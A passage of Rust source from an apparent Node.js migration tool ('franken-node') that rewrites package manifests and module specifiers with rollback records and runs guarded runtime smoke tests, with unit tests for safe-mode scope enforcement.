                finding.source.split('#').next().unwrap_or(&finding.source).to_owned()
            ),
            recommendation: Some(
                "Resolve the named npm declaration, pin, workspace or lifecycle issue and rerun migrate audit; no package installation was performed. Non-npm lockfiles and installed-content authenticity are outside this metadata assessment.".into()
            ),
        });
    }
    Ok(())
}

pub fn render_audit_report(
    report: &MigrationAuditReport,
    format: AuditOutputFormat,
) -> anyhow::Result<String> {
    match format {
        AuditOutputFormat::Json => serde_json::to_string_pretty(report)
            .map_err(|err| anyhow::anyhow!("failed to serialize migration audit JSON: {err}")),
        AuditOutputFormat::Text => Ok(render_human_audit_report(report)),
        AuditOutputFormat::Sarif => render_sarif(report),
    }
}

// Rollback preimages are executable recovery data, not a diagnostic preview.
// Never evict earlier edits to make room for later ones: that would install an
// incomplete migration while reporting the entire plan as applied.
fn record_rewrite_rollback_entry(
    entries: &mut Vec<MigrationRollbackEntry>,
    entry: MigrationRollbackEntry,
) -> anyhow::Result<()> {
    anyhow::ensure!(
        entries.len() < MAX_TOTAL_FINDINGS,
        "rewrite plan exceeds entry limit"
    );
    let total = entries
        .iter()
        .chain(std::iter::once(&entry))
        .try_fold(0_usize, |total, item| {
            total
                .checked_add(item.original_content.len())
                .and_then(|value| value.checked_add(item.rewritten_content.len()))
        })
        .ok_or_else(|| anyhow::anyhow!("rewrite plan byte count overflow"))?;
    anyhow::ensure!(
        total <= 256 * 1024 * 1024,
        "rewrite plan exceeds total byte budget"
    );
    entries.push(entry);
    Ok(())
}

pub fn run_rewrite(project_path: &Path, apply: bool) -> anyhow::Result<MigrationRewriteReport> {
    run_rewrite_with_inventory(project_path, apply, None)
}

fn run_rewrite_with_inventory(
    project_path: &Path,
    apply: bool,
    mut scanner: Option<&mut builtin_inventory::Scanner>,
) -> anyhow::Result<MigrationRewriteReport> {
    ensure_migration_project_path(project_path, "rewrite")?;

    // Hold the cooperative lock through recovery AND planning. A previous
    // interrupted installation must be restored before computing fresh edits.
    // Dry-run must not acquire a lock, create backups, or recover live sources.
    #[cfg(target_os = "linux")]
    let transaction = if apply {
        Some(rewrite_transaction::RewriteTransaction::open(project_path)?)
    } else {
        None
    };

    let files: Vec<PathBuf> = collect_project_files(project_path)?;
    let mut package_manifests_scanned = 0_usize;
    let mut rewrites_planned = 0_usize;
    let mut rewrites_applied = 0_usize;
    let mut manual_review_items = 0_usize;
    let mut entries = Vec::new();
    let mut rollback_entries = Vec::new();

    for path in files {
        let relative_path = relative_display(project_path, &path);
        let is_package_manifest = path
            .file_name()
            .and_then(std::ffi::OsStr::to_str)
            .is_some_and(|name| name == "package.json");

        if is_package_manifest {
            package_manifests_scanned = package_manifests_scanned.saturating_add(1);
            let raw = match read_file_bounded(&path) {
                Ok(content) => content,
                Err(err) => {
                    manual_review_items = manual_review_items.saturating_add(1);
                    push_bounded(
                        &mut entries,
                        MigrationRewriteEntry {
                            id: String::new(),
                            path: Some(relative_path),
                            action: MigrationRewriteAction::ManifestReadError,
                            detail: format!("unable to read package manifest: {err}"),
                            applied: false,
                        },
                        MAX_TOTAL_FINDINGS,
                    );
                    continue;
                }
            };

            let mut manifest = match serde_json::from_str::<serde_json::Value>(&raw) {
                Ok(value) => value,
                Err(err) => {
                    manual_review_items = manual_review_items.saturating_add(1);
                    push_bounded(
                        &mut entries,
                        MigrationRewriteEntry {
                            id: String::new(),
                            path: Some(relative_path),
                            action: MigrationRewriteAction::ManifestParseError,
                            detail: format!("package manifest JSON parse failed: {err}"),
                            applied: false,
                        },
                        MAX_TOTAL_FINDINGS,
                    );
                    continue;
                }
            };

            for script_name in collect_risky_script_names(&manifest) {
                manual_review_items = manual_review_items.saturating_add(1);
                push_bounded(
                    &mut entries,
                    MigrationRewriteEntry {
                        id: String::new(),
                        path: Some(relative_path.clone()),
                        action: MigrationRewriteAction::ManualScriptReview,
                        detail: format!("script `{script_name}` requires manual hardening review"),
                        applied: false,
                    },
                    MAX_TOTAL_FINDINGS,
                );
            }

            let (mut script_rewrites, script_reviews) =
                collect_package_script_rewrites(&manifest, path.parent().unwrap_or(project_path));
            for detail in script_reviews {
                manual_review_items = manual_review_items.saturating_add(1);
                push_bounded(
                    &mut entries,
                    MigrationRewriteEntry {
                        id: String::new(),
                        path: Some(relative_path.clone()),
                        action: MigrationRewriteAction::ManualScriptReview,
                        detail,
                        applied: false,
                    },
                    MAX_TOTAL_FINDINGS,
                );
            }
            // Validate every entry before exposing a replacement for this script.
            // Independent scripts in the same manifest can still be migrated.
            script_rewrites.retain(|script_rewrite| {
                let graph_entry =
                    build_module_graph_entry(project_path, &path, &relative_path, script_rewrite);
                let eligible = graph_entry.action == MigrationRewriteAction::ModuleGraphDiscovery;
                if !eligible {
                    manual_review_items = manual_review_items.saturating_add(1);
                }
                push_bounded(&mut entries, graph_entry, MAX_TOTAL_FINDINGS);
                eligible
            });

            let engine_pin_changed = ensure_node_engine_pin(&mut manifest);
            let package_script_rewrite_count =
                apply_package_script_rewrites(&mut manifest, &script_rewrites);
            let manifest_changed = engine_pin_changed || package_script_rewrite_count > 0;

            if manifest_changed {
                rewrites_planned = rewrites_planned.saturating_add(1);
                let rewritten = serde_json::to_string_pretty(&manifest)
                    .map(|rendered| format!("{rendered}\n"))
                    .map_err(|err| {
                        anyhow::anyhow!(
                            "failed serializing rewritten package manifest {}: {err}",
                            relative_path
                        )
                    })?;

                if apply {
                    #[cfg(not(target_os = "linux"))]
                    {
                        write_migration_backup(project_path, &path, &raw)?;
                        write_migration_file_atomically(project_path, &path, &rewritten)?;
                    }
                    rewrites_applied = rewrites_applied.saturating_add(1);
                }

                if engine_pin_changed {
                    push_bounded(
                        &mut entries,
                        MigrationRewriteEntry {
                            id: String::new(),
                            path: Some(relative_path.clone()),
                            action: MigrationRewriteAction::PinNodeEngine,
                            detail:
                                "set engines.node to >=20 <23 to reduce migration runtime drift"
                                    .to_string(),
                            applied: apply,
                        },
                        MAX_TOTAL_FINDINGS,
                    );
                }
                for script_rewrite in &script_rewrites {
                    if let Some(rewritten_command) = &script_rewrite.rewritten_command {
                        push_bounded(
                            &mut entries,
                            MigrationRewriteEntry {
                                id: String::new(),
                                path: Some(relative_path.clone()),
                                action: MigrationRewriteAction::RewritePackageScript,
                                detail: format!(
                                    "rewrote package script `{}`: `{}` -> `{}`",
                                    script_rewrite.script_name,
                                    script_rewrite.original_command,
                                    rewritten_command
                                ),
                                applied: apply,
                            },
                            MAX_TOTAL_FINDINGS,
                        );
                    }
                }
                record_rewrite_rollback_entry(
                    &mut rollback_entries,
                    MigrationRollbackEntry {
                        path: relative_path,
                        original_content: raw,
                        rewritten_content: rewritten,
                    },
                )?;
            }
            continue;
        }

        if !is_migration_source_file(&path) {
            continue;
        }

        let source = read_file_bounded(&path);
        if let Some(scanner) = scanner.as_deref_mut()
            && !is_declaration_source_file(&path)
        {
            scanner.observe(&path, &relative_path, source.as_deref().ok());
        }
        let raw = match source {
            Ok(content) => content,
            Err(err) => {
                manual_review_items = manual_review_items.saturating_add(1);
                push_bounded(
                    &mut entries,
                    MigrationRewriteEntry {
                        id: String::new(),
                        path: Some(relative_path),
                        action: MigrationRewriteAction::ManualModuleReview,
                        detail: format!(
                            "unable to read JavaScript source for module rewrite: {err}"
                        ),
                        applied: false,
                    },
                    MAX_TOTAL_FINDINGS,
                );
                continue;
            }
        };

        let (rewrite_action, rewrite) = plan_source_rewrite(project_path, &path, &raw);
        let module_specifiers::Rewrite {
            rewritten_content,
            rewrite_count,
            manual_findings,
        } = rewrite;
        for detail in manual_findings {
            manual_review_items = manual_review_items.saturating_add(1);
            push_bounded(
                &mut entries,
                MigrationRewriteEntry {
                    id: String::new(),
                    path: Some(relative_path.clone()),
                    action: MigrationRewriteAction::ManualModuleReview,
                    detail,
                    applied: false,
                },
                MAX_TOTAL_FINDINGS,
            );
        }

        if rewrite_count > 0 {
            rewrites_planned = rewrites_planned.saturating_add(1);
            if apply {
                #[cfg(not(target_os = "linux"))]
                {
                    write_migration_backup(project_path, &path, &raw)?;
                    write_migration_file_atomically(project_path, &path, &rewritten_content)?;
                }
                rewrites_applied = rewrites_applied.saturating_add(1);
            }

            let rewrite_detail = if rewrite_action == MigrationRewriteAction::RewriteCommonJsRequire
            {
                format!(
                    "normalized {rewrite_count} CommonJS builtin specifier(s) without changing module format or load order"
                )
            } else {
                format!(
                    "rewrote {rewrite_count} ESM import/export specifier(s) for runtime compatibility"
                )
            };
            push_bounded(
                &mut entries,
                MigrationRewriteEntry {
                    id: String::new(),
                    path: Some(relative_path.clone()),
                    action: rewrite_action,
                    detail: rewrite_detail,
                    applied: apply,
                },
                MAX_TOTAL_FINDINGS,
            );
            record_rewrite_rollback_entry(
                &mut rollback_entries,
                MigrationRollbackEntry {
                    path: relative_path,
                    original_content: raw,
                    rewritten_content,
                },
            )?;
        }
    }

    if package_manifests_scanned == 0 {
        manual_review_items = manual_review_items.saturating_add(1);
        push_bounded(
            &mut entries,
            MigrationRewriteEntry {
                id: String::new(),
                path: None,
                action: MigrationRewriteAction::NoPackageManifest,
                detail: "no package.json files found; manifest pin rewrite unavailable".to_string(),
                applied: false,
            },
            MAX_TOTAL_FINDINGS,
        );
    }

    entries.sort_by(|left, right| {
        left.path
            .cmp(&right.path)
            .then_with(|| left.action.cmp(&right.action))
            .then_with(|| left.detail.cmp(&right.detail))
    });
    for (index, entry) in entries.iter_mut().enumerate() {
        entry.id = format!("mig-rewrite-{:03}", index.saturating_add(1));
    }

    #[cfg(target_os = "linux")]
    if let Some(transaction) = transaction {
        let plan = rollback_entries
            .iter()
            .map(|entry| rewrite_transaction::Edit {
                path: &entry.path,
                before: entry.original_content.as_bytes(),
                after: entry.rewritten_content.as_bytes(),
            })
            .collect::<Vec<_>>();
        transaction.apply(&plan)?;
    }

    Ok(MigrationRewriteReport {
        schema_version: "1.0.0".to_string(),
        project_path: project_path.to_string_lossy().replace('\\', "/"),
        generated_at_utc: chrono::Utc::now().to_rfc3339(),
        apply_mode: apply,
        package_manifests_scanned,
        rewrites_planned,
        rewrites_applied,
        manual_review_items,
        entries,
        rollback_entries,
    })
}

#[must_use]
pub fn build_rollback_plan(report: &MigrationRewriteReport) -> MigrationRollbackPlan {
    let plan = MigrationRollbackPlan {
        schema_version: "1.0.0".to_string(),
        project_path: report.project_path.clone(),
        generated_at_utc: chrono::Utc::now().to_rfc3339(),
        apply_mode: report.apply_mode,
        entry_count: report.rollback_entries.len(),
        entries: report.rollback_entries.clone(),
    };
    debug_assert!(
        validate_rollback_plan(&plan, &default_rollback_validation_policy()).is_ok(),
        "generated migration rollback plan must satisfy the default validation policy"
    );
    plan
}

#[must_use]
pub fn render_rewrite_report(report: &MigrationRewriteReport) -> String {
    let mut output = String::new();
    let _ = writeln!(&mut output, "franken-node migrate rewrite");
    let _ = writeln!(&mut output, "target: {}", report.project_path);
    let _ = writeln!(
        &mut output,
        "mode: {}",
        if report.apply_mode {
            "apply"
        } else {
            "dry-run"
        }
    );
    let _ = writeln!(
        &mut output,
        "summary: manifests={} rewrites_planned={} rewrites_applied={} manual_review_items={}",
        report.package_manifests_scanned,
        report.rewrites_planned,
        report.rewrites_applied,
        report.manual_review_items
    );

    if report.entries.is_empty() {
        let _ = writeln!(&mut output, "entries: none");
        return output;
    }

    let _ = writeln!(&mut output, "entries ({}):", report.entries.len());
    for entry in &report.entries {
        let _ = writeln!(
            &mut output,
            "- [{}:{:?}] {}{} (applied={})",
            entry.id,
            entry.action,
            entry.detail,
            entry
                .path
                .as_ref()
                .map_or_else(String::new, |path| format!(" (path: {path})")),
            entry.applied
        );
    }

    output
}

fn runtime_smoke_prerequisite_failure_check() -> MigrationValidationCheck {
    MigrationValidationCheck {
        id: "mig-validate-005".to_string(),
        passed: false,
        message: "runtime smoke test skipped because static validation checks failed".to_string(),
        remediation: Some(
            "Resolve static migration validation failures before executing transformed-runtime smoke validation."
                .to_string(),
        ),
    }
}

fn runtime_smoke_result_check(
    result: anyhow::Result<MigrationRuntimeSmokeReceipt>,
) -> MigrationValidationCheck {
    match result {
        Ok(receipt) => MigrationValidationCheck {
            id: "mig-validate-005".to_string(),
            passed: true,
            message: format!(
                "runtime smoke test passed: runtime={} target={} exit_code={} receipt_round_trip=true",
                receipt.runtime, receipt.target, receipt.exit_code
            ),
            remediation: Some(
                "Keep the transformed project executable under the native franken-node runtime and its configured policy."
                    .to_string(),
            ),
        },
        Err(err) => MigrationValidationCheck {
            id: "mig-validate-005".to_string(),
            passed: false,
            message: format!("runtime smoke test failed: {err:#}"),
            remediation: Some(
                "Resolve the native franken-node execution or policy failure; Node/Bun success is reference evidence, not migration readiness."
                    .to_string(),
            ),
        },
    }
}

#[cfg(not(target_os = "linux"))]
fn execute_migration_runtime_smoke(
    project_path: &Path,
    include_hooks: bool,
) -> anyhow::Result<MigrationRuntimeSmokeReceipt> {
    let plan = select_migration_runtime_smoke_plan_with_hooks(project_path, include_hooks)?;
    // Validate the implementation the operator invoked, including renamed
    // binaries. Never try a different implementation after a native failure:
    // that would turn a policy denial or unsupported feature into a false PASS.
    let native_executable = crate::resolve_product_cli_executable().map_err(|err| {
        anyhow::anyhow!("failed locating native migration smoke executable: {err}")
    })?;
    anyhow::ensure!(
        plan.steps.len() == 1,
        "sequential native smoke currently requires Linux process supervision"
    );
    plan.check_script_guard()?;
    execute_migration_runtime_smoke_with_target_guarded(
        &native_executable,
        &plan.resolve_step(&plan.steps[0])?,
        None,
    )
}

#[cfg(target_os = "linux")]
fn execute_migration_runtime_smoke_plan_guarded(
    native_executable: &Path,
    plan: &MigrationRuntimeSmokePlan,
    original_control: Option<&dyn Fn() -> anyhow::Result<()>>,
    original_project: Option<&crate::runtime::safe_mode::AdmittedSafeModeProject>,
    deadline: Instant,
) -> anyhow::Result<MigrationRuntimeSmokeReceipt> {
    let deadline = deadline.min(Instant::now() + MIGRATION_VALIDATE_RUNTIME_TIMEOUT);
    let stage = crate::runtime::safe_mode::AdmittedSafeModeProject::capture(&plan.project_root)?;
    let directories = plan.scope_directories()?;
    let resolved_original = std::cell::RefCell::new(BTreeSet::<PathBuf>::new());
    let control = || -> anyhow::Result<()> {
        if let Some(original_control) = original_control {
            original_control()?;
        }
        for directory in &directories {
            stage.enforce_relative_execution_scope(directory)?;
        }
        if let Some(original) = original_project {
            original.enforce_reference_execution()?;
            for directory in resolved_original.borrow().iter() {
                original.enforce_relative_execution_scope(directory)?;
            }
        }
        Ok(())
    };
    let steps = smoke_sequence::run(
        &plan.steps,
        deadline,
        MIGRATION_RUNTIME_PIPE_DRAIN_TIMEOUT,
        &control,
        |_, step| {
            plan.check_script_guard()?;
            let target = plan.resolve_step(step)?;
            // The generated target's physical scope may differ from its planned
            // lexical path. Retain that corresponding original scope as well.
            if original_project.is_some() {
                let parent = target
                    .entry_path
                    .parent()
                    .ok_or_else(|| anyhow::anyhow!("smoke entry has no parent"))?;
                resolved_original
                    .borrow_mut()
                    .insert(parent.strip_prefix(&plan.project_root)?.to_owned());
            }
            Ok(smoke_sequence::PreparedStep {
                command: native_migration_smoke_command(native_executable, &target)?,
                entry_path: target.entry_path,
                display: target.display,
                arguments: target.guest_args,
            })
        },
    )?;
    let first = &steps[0];
    let receipt = if steps.len() == 1 {
        MigrationRuntimeSmokeReceipt {
            schema_version: "franken-node/migrate-validate-runtime-smoke/v1".into(),
            runtime: "franken-node".into(),
            target: first.target.clone(),
            exit_code: first.exit_code,
            stdout_sha256: first.stdout_sha256.clone(),
            stderr_sha256: first.stderr_sha256.clone(),
            steps: Vec::new(),
        }
    } else {
        let summary_hash = |field: &[u8], hashes: Vec<&str>| {
            let mut hash = Sha256::new();
            hash.update(b"franken-node/migrate-validate-runtime-smoke/sequence-output-sha256/v2\0");
            update_sha256_len_prefixed(&mut hash, field);
            hash.update((hashes.len() as u64).to_le_bytes());
            for digest in hashes {
                update_sha256_len_prefixed(&mut hash, digest.as_bytes());
            }
            hex::encode(hash.finalize())
        };
        MigrationRuntimeSmokeReceipt {
            schema_version: "franken-node/migrate-validate-runtime-smoke/v2".into(),
            runtime: "franken-node".into(),
            target: format!("{} ({} sequential commands)", first.target, steps.len()),
            exit_code: 0,
            stdout_sha256: summary_hash(
                b"stdout",
                steps
                    .iter()
                    .map(|step| step.stdout_sha256.as_str())
                    .collect(),
            ),
            stderr_sha256: summary_hash(
                b"stderr",
                steps
                    .iter()
                    .map(|step| step.stderr_sha256.as_str())
                    .collect(),
            ),
            steps,
        }
    };
    verify_runtime_smoke_receipt_round_trip(&receipt)?;
    anyhow::ensure!(
        Instant::now() < deadline,
        "native smoke receipt exhausted sequence deadline"
    );
    control()?;
    anyhow::ensure!(
        Instant::now() < deadline,
        "native smoke final control exhausted sequence deadline"
    );
    Ok(receipt)
}

fn native_migration_smoke_command(
    native_executable: &Path,
    smoke_target: &MigrationRuntimeSmokeTarget,
) -> anyhow::Result<Command> {
    // `run` deliberately rejects absolute and parent-traversing content paths.
    // Keep the target's working directory semantics without relaxing that
    // public boundary or mistakenly resolving a relative path twice.
    let relative = smoke_target
        .entry_path
        .strip_prefix(&smoke_target.working_dir)
        .map_err(|err| {
            anyhow::anyhow!("smoke entrypoint is outside its working directory: {err}")
        })?;
    if relative.as_os_str().is_empty()
        || relative
            .components()
            .any(|part| !matches!(part, std::path::Component::Normal(_)))
    {
        anyhow::bail!("smoke entrypoint must be a file beneath its working directory");
    }
    let mut command = Command::new(native_executable);
    command.arg("run");
    match &smoke_target.invocation {
        SmokeInvocation::File => command.arg(Path::new(".").join(relative)),
        SmokeInvocation::PackageBin(name) => command.arg(".").arg(format!("--package-bin={name}")),
        SmokeInvocation::Directory(operand) => command.arg(operand),
    };
    command
        .arg("--runtime")
        .arg("franken-engine")
        .arg("--engine-bin")
        .arg(native_executable)
        .arg("--json")
        // This is an admission check, not an operator-requested degraded run.
        .env_remove("FRANKEN_NODE_ALLOW_DEGRADED_RUNTIME_FALLBACK")
        // Do not override a project's strict policy with balanced defaults.
        .current_dir(&smoke_target.working_dir);
    if !smoke_target.guest_args.is_empty() {
        // The separator belongs to our native command. Any original guest
        // separator remains an ordinary argument after it, as do option-like
        // guest values that must never change the selected engine or policy.
        command.arg("--").args(&smoke_target.guest_args);
    }
    Ok(command)
}

#[cfg(test)]
fn execute_migration_runtime_smoke_with_target(
    native_executable: &Path,
    smoke_target: &MigrationRuntimeSmokeTarget,
) -> anyhow::Result<MigrationRuntimeSmokeReceipt> {
    execute_migration_runtime_smoke_with_target_guarded(native_executable, smoke_target, None)
}

#[cfg(all(test, target_os = "linux"))]
fn execute_migration_runtime_smoke_with_target_guarded(
    native_executable: &Path,
    smoke_target: &MigrationRuntimeSmokeTarget,
    original_control: Option<&dyn Fn() -> anyhow::Result<()>>,
) -> anyhow::Result<MigrationRuntimeSmokeReceipt> {
    execute_migration_runtime_smoke_plan_guarded(
        native_executable,
        &MigrationRuntimeSmokePlan::single(smoke_target.clone()),
        original_control,
        None,
        Instant::now() + MIGRATION_VALIDATE_RUNTIME_TIMEOUT,
    )
}

#[cfg(not(target_os = "linux"))]
fn execute_migration_runtime_smoke_with_target_guarded(
    native_executable: &Path,
    smoke_target: &MigrationRuntimeSmokeTarget,
    original_control: Option<&dyn Fn() -> anyhow::Result<()>>,
) -> anyhow::Result<MigrationRuntimeSmokeReceipt> {
    let scope =
        crate::runtime::safe_mode::AdmittedSafeModeScope::capture(&smoke_target.entry_path)?;
    let control = || -> anyhow::Result<()> {
        if let Some(original_control) = original_control {
            original_control()?;
        }
        scope.enforce_reference_execution()
    };
    control()?;
    let mut command = native_migration_smoke_command(native_executable, smoke_target)?;
    let output = run_command_with_timeout(&mut command, MIGRATION_VALIDATE_RUNTIME_TIMEOUT)?;
    control()?;
    let exit_code = output
        .status
        .code()
        .ok_or_else(|| anyhow::anyhow!("runtime smoke process terminated by signal"))?;
    if !output.status.success() {
        // `run --json` writes admission errors to stdout. Preserve that
        // structured reason without copying guest output into the report.
        let native_error = serde_json::from_slice::<serde_json::Value>(&output.stdout)
            .ok()
            .filter(|report| {
                report["schema_version"] == "franken-node/run-error-cli/v1" && report["ok"] == false
            })
            .and_then(|report| report["error"].as_str().map(str::to_owned));
        let native_error = native_error
            .map(|error| format!("error={error}; "))
            .unwrap_or_default();
        anyhow::bail!(
            "native runtime `franken-node` exited with code {exit_code}; {native_error}stderr={}",
            String::from_utf8_lossy(&output.stderr).trim()
        );
    }

    smoke_sequence::verify_native_receipt(&output, &smoke_target.working_dir)?;

    let receipt = MigrationRuntimeSmokeReceipt {
        schema_version: "franken-node/migrate-validate-runtime-smoke/v1".to_string(),
        runtime: "franken-node".to_string(),
        target: smoke_target.display.clone(),
        exit_code,
        stdout_sha256: migration_runtime_smoke_stdout_sha256_hex(&output.stdout),
        stderr_sha256: migration_runtime_smoke_stderr_sha256_hex(&output.stderr),
        steps: Vec::new(),
    };
    verify_runtime_smoke_receipt_round_trip(&receipt)?;
    Ok(receipt)
}

#[cfg(all(test, target_os = "linux"))]
mod smoke_safe_mode_tests {
    use super::*;
    use crate::runtime::safe_mode::{
        AdmittedSafeModeScope, SafeModeController, SafeModeEntryReason,
    };

    #[test]
    fn safe_mode_smoke_retains_original_ancestry_after_private_staging() {
        let original = tempfile::tempdir().unwrap();
        let project = original.path().join("project");
        let staged = tempfile::tempdir().unwrap();
        for root in [project.as_path(), staged.path()] {
            std::fs::create_dir_all(root.join("nested")).unwrap();
            std::fs::write(
                root.join("package.json"),
                r#"{"name":"smoke","main":"nested/index.cjs"}"#,
            )
            .unwrap();
            std::fs::write(root.join("nested/index.cjs"), "console.log(42);").unwrap();
        }
        let target = select_migration_runtime_smoke_target(&project).unwrap();
        let original_control = AdmittedSafeModeScope::capture(&target.entry_path).unwrap();
        let mut controller = SafeModeController::with_default_config();
        controller.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-11-11T00:00:00Z",
            "trusted",
            Vec::new(),
        );
        let state = original.path().join(".franken-node/safe-mode/state.json");
        std::fs::create_dir_all(state.parent().unwrap()).unwrap();
        std::fs::write(&state, serde_json::to_vec(&controller).unwrap()).unwrap();
        let error = execute_migration_runtime_smoke_with_target(
            Path::new("/must-not-be-launched"),
            &target,
        )
        .unwrap_err();
        assert!(
            format!("{error:#}").contains("active safe mode"),
            "{error:#}"
        );
        let staged_target = select_migration_runtime_smoke_target(staged.path()).unwrap();
        let error = execute_migration_runtime_smoke_with_target_guarded(
            Path::new("/must-not-be-launched"),
            &staged_target,
            Some(&|| original_control.enforce_reference_execution()),
        )
        .unwrap_err();
        assert!(
            format!("{error:#}").contains("active safe mode"),
            "{error:#}"
        );
        assert!(!staged.path().join(".franken-node").exists());
    }

    fn block_scope(directory: &Path) {
        let mut controller = SafeModeController::with_default_config();
        controller.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-12-01T00:00:00Z",
            "trusted",
            Vec::new(),
        );
        let state = directory.join(".franken-node/safe-mode/state.json");
        std::fs::create_dir_all(state.parent().unwrap()).unwrap();
        std::fs::write(state, serde_json::to_vec(&controller).unwrap()).unwrap();
    }

    #[test]
    fn compound_smoke_plan_defers_generated_files_and_refuses_recipe_drift() {
        let root = tempfile::tempdir().unwrap();
        let manifest = root.path().join("package.json");
        std::fs::write(
            &manifest,
            r#"{"scripts":{"smoke":"node setup.cjs && node generated/check.cjs --json ''"}}"#,
        )
        .unwrap();
        std::fs::write(root.path().join("setup.cjs"), "console.log('setup');").unwrap();
        let plan = select_migration_runtime_smoke_plan(root.path()).unwrap();
        assert_eq!(plan.steps.len(), 2);
        assert!(plan.resolve_step(&plan.steps[0]).is_ok());
        assert!(plan.resolve_step(&plan.steps[1]).is_err());
        std::fs::create_dir(root.path().join("generated")).unwrap();
        std::fs::write(
            root.path().join("generated/check.cjs"),
            "console.log('generated');",
        )
        .unwrap();
        assert_eq!(
            plan.resolve_step(&plan.steps[1]).unwrap().guest_args,
            ["--json", ""]
        );
        plan.check_script_guard().unwrap();
        std::fs::write(
            &manifest,
            r#"{"scripts":{"smoke":"node setup.cjs && node other.cjs"}}"#,
        )
        .unwrap();
        assert!(
            plan.check_script_guard()
                .unwrap_err()
                .to_string()
                .contains("changed after smoke planning")
        );
        std::fs::write(
            &manifest,
            r#"{"scripts":{"smoke":"node absent.cjs && echo unsupported"}}"#,
        )
        .unwrap();
        assert!(
            select_migration_runtime_smoke_plan(root.path())
                .unwrap_err()
                .to_string()
                .contains("cannot preserve")
        );
    }

    #[test]
    fn future_smoke_alias_retains_existing_physical_operator_ancestry() {
        use std::os::unix::fs::symlink;
        let root = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(root.path().join("restricted/child")).unwrap();
        symlink("restricted/child", root.path().join("alias")).unwrap();
        std::fs::write(
            root.path().join("package.json"),
            r#"{"scripts":{"smoke":"node setup.cjs && node alias/generated.cjs"}}"#,
        )
        .unwrap();
        std::fs::write(root.path().join("setup.cjs"), "console.log('setup');").unwrap();
        let plan = select_migration_runtime_smoke_plan(root.path()).unwrap();
        let directories = plan.scope_directories().unwrap();
        assert!(directories.contains(&PathBuf::from("restricted/child")));
        let original =
            crate::runtime::safe_mode::AdmittedSafeModeProject::capture(&plan.project_root)
                .unwrap();
        block_scope(&root.path().join("restricted"));
        assert!(directories.iter().any(|directory| {
            original
                .enforce_relative_execution_scope(directory)
                .is_err()
        }));
        assert!(!root.path().join("alias/generated.cjs").exists());
    }

    #[test]
    fn generated_smoke_alias_checks_original_resolved_scope_before_native_launch() {
        use std::os::unix::fs::symlink;
        let original_root = tempfile::tempdir().unwrap();
        let stage = tempfile::tempdir().unwrap();
        let original =
            crate::runtime::safe_mode::AdmittedSafeModeProject::capture(original_root.path())
                .unwrap();
        std::fs::create_dir_all(stage.path().join("restricted/child")).unwrap();
        std::fs::write(
            stage.path().join("restricted/child/app.cjs"),
            "console.log('guarded');",
        )
        .unwrap();
        std::fs::write(
            stage.path().join("package.json"),
            r#"{"scripts":{"smoke":"node generated.cjs"}}"#,
        )
        .unwrap();
        let plan = select_migration_runtime_smoke_plan(stage.path()).unwrap();
        assert!(plan.resolve_step(&plan.steps[0]).is_err());
        symlink(
            "restricted/child/app.cjs",
            stage.path().join("generated.cjs"),
        )
        .unwrap();
        block_scope(&original_root.path().join("restricted"));
        let error = execute_migration_runtime_smoke_plan_guarded(
            Path::new("/must-not-be-launched"),
            &plan,
            Some(&|| original.enforce_reference_execution()),
            Some(&original),
            Instant::now() + MIGRATION_VALIDATE_RUNTIME_TIMEOUT,
        )
        .unwrap_err();
        assert!(
            format!("{error:#}").contains("active safe mode"),
            "{error:#}"
        );
    }
}

#[cfg(test)]
fn select_migration_runtime_smoke_target(
    project_path: &Path,
) -> anyhow::Result<MigrationRuntimeSmokeTarget> {
    let plan = select_migration_runtime_smoke_plan(project_path)?;
    anyhow::ensure!(
        plan.steps.len() == 1,
        "selected npm script requires sequential smoke execution"
    );
    plan.resolve_step(&plan.steps[0])
}

#[cfg(test)]
fn select_migration_runtime_smoke_plan(
    project_path: &Path,
) -> anyhow::Result<MigrationRuntimeSmokePlan> {
    select_migration_runtime_smoke_plan_with_hooks(project_path, false)
}

fn select_migration_runtime_smoke_plan_with_hooks(
    project_path: &Path,
    include_hooks: bool,
) -> anyhow::Result<MigrationRuntimeSmokePlan> {
    let project_root = std::fs::canonicalize(project_path).map_err(|err| {
        anyhow::anyhow!(
            "failed canonicalizing migration smoke project {}: {err}",
            project_path.display()
        )
    })?;
    let manifest_path = select_smoke_package_manifest(project_path)?;
    let manifest_path =
        canonicalize_project_package_manifest_path(&project_root, &manifest_path, "runtime smoke")?;
    let manifest_dir = manifest_path.parent().unwrap_or(project_root.as_path());
    let manifest_raw = read_file_bounded(&manifest_path).map_err(|err| {
        anyhow::anyhow!(
            "failed reading package manifest {} for runtime smoke target: {err}",
            manifest_path.display()
        )
    })?;
    let manifest: serde_json::Value = serde_json::from_str(&manifest_raw).map_err(|err| {
        anyhow::anyhow!(
            "failed parsing package manifest {} for runtime smoke target: {err}",
            manifest_path.display()
        )
    })?;

    let manifest_display = relative_display(&project_root, &manifest_path);

    let exports = manifest.get("exports").filter(|value| !value.is_null());
    let scripts = manifest.get("scripts");
    let validation_script = ["smoke", "validate", "test"]
        .into_iter()
        .find(|name| scripts.and_then(|scripts| scripts.get(name)).is_some());
    // A library or executable entry is useful as a smoke fallback, but its
    // successful load says nothing about a validation command the author named.
    let script = if let Some(name) = validation_script {
        Some(name.to_owned())
    } else {
        if let Some(exports) = exports {
            // A subpath-only package can still declare a separate executable.
            // No root export means that we cannot guess an index file below.
            let subpaths_only = exports.as_object().is_some_and(|members| {
                !members.is_empty() && members.keys().all(|key| key.starts_with("./"))
            });
            if !subpaths_only {
                return select_export_smoke_target(
                    &project_root,
                    manifest_dir,
                    &manifest_display,
                    &manifest_raw,
                )
                .map(MigrationRuntimeSmokePlan::single);
            }
        }
        if exports.is_none() {
            for label in ["main", "module"] {
                if let Some(entry) = manifest.get(label).and_then(serde_json::Value::as_str)
                    && let Some(target) = build_runtime_smoke_target(
                        &project_root,
                        manifest_dir,
                        &manifest_display,
                        label,
                        entry,
                    )
                {
                    return Ok(MigrationRuntimeSmokePlan::single(target));
                }
            }
        }
        if let Some(target) =
            smoke_bin::select(&manifest, &project_root, manifest_dir, &manifest_display)?
        {
            return Ok(MigrationRuntimeSmokePlan::single(target));
        }
        if scripts.and_then(|scripts| scripts.get("start")).is_some() {
            Some("start".to_owned())
        } else if exports.is_some() {
            None
        } else {
            collect_package_script_rewrites(&manifest, manifest_dir)
                .0
                .into_iter()
                .next()
                .map(|rewrite| rewrite.script_name)
        }
    };

    if let Some(script_name) = script {
        let parsed = smoke_script::resolve(scripts, &script_name, include_hooks).map_err(|reason| {
            anyhow::anyhow!(
